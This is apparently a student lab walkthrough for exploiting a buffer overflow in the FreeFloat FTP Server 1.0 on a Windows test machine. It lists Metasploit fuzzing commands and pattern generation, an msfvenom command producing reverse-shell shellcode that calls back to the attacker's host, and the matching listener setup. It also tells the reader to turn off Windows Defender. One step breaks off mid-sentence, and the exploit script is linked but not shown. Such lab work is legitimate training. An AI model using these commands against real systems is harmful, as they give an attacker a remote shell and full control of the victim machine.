### Configuration

Configuration for this vulnerable app is pretty straight forward and easy. Download the vulnerable app [here](https://www.exploit-db.com/apps/687ef6f72dcbbf5b2506e80a375377fa-freefloatftpserver.zip). Navigate to the downloaded zip file, extract the files, go into the extracted files, go to Win32 and run FTPServer.exe. It should look like below when started (you may have to look at hidden icons on bottom right for it to pop up).

![](https://github.com/richnadeau/Capstone/blob/main/FreeFloat-FTP-1.0/Screenshots/FreeFloat-Exe-Running.JPG?raw=true)

Go and make sure Windows Defender (Including realtime protected, firewall, etc.) is all turned off as well so that nothing interrupts the exploit.

### Exploitation

The exploitation for this vulnerable app is not so straight forward. First we will need to fuzz the service to see what the string size is when it crashes. We can use meterpreter to help with fuzzing FTP.

`use auxiliary/fuzzers/ftp/ftp_pre_post`

`set RHOSTS TARGET.IP`

`exploit`

![](https://github.com/richnadeau/Capstone/blob/main/FreeFloat-FTP-1.0/Screenshots/Fuzz.JPG?raw=true)

NOTE: Play with the options of this module to get the most accurate string size for when the app actually crashes. Keep the string size it crashes at in mind as we move forward.

Instead, we can also use a python script that we can create to find out at which byte the program crashes. I made one called [fuzzer.py](https://github.com/richnadeau/Capstone/blob/main/FreeFloat-FTP-1.0/Python/Fuzzer.py) that worked in this instance.

Once we get a general idea about what byte the program crashes at, we can start to narrow down which exact byte it is by generating a random pattern using `msf-pattern_create -l 300` (I used 300 as that is when the fuzzer told me my program crashed at). Now we can adjust our initial fuzzer script to help us find the exact byte in which the program crashes. I mad a modified script called 

Then on our Kali VM, we will want to generate our shellcode to insert into the python script.

`msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP.OF.LOCAL.MACHINE LPORT=4444 -b '\x00\x0A\x0D' -f python`

Before running the Python script, we will want to set up our listener using meterpreter.

`use exploit/multi/handler`

`set payload windows/meterpreter/reverse_tcp`

`set LHOST IP.OF.LOCAL.MACHINE`

`set LPORT 4444`

`exploit`


Now we can edit and run the [Python script](https://github.com/richnadeau/Capstone/blob/main/FreeFloat-FTP-1.0/Python/Exploit.py) here to try and exploit the FreeFloat FTP server. Edit the target IP, the shell code you generated should be inserted in the script as well,  and pay attention to the string size as well since we will need to edit that to make sure the application inserts what we need at the right place.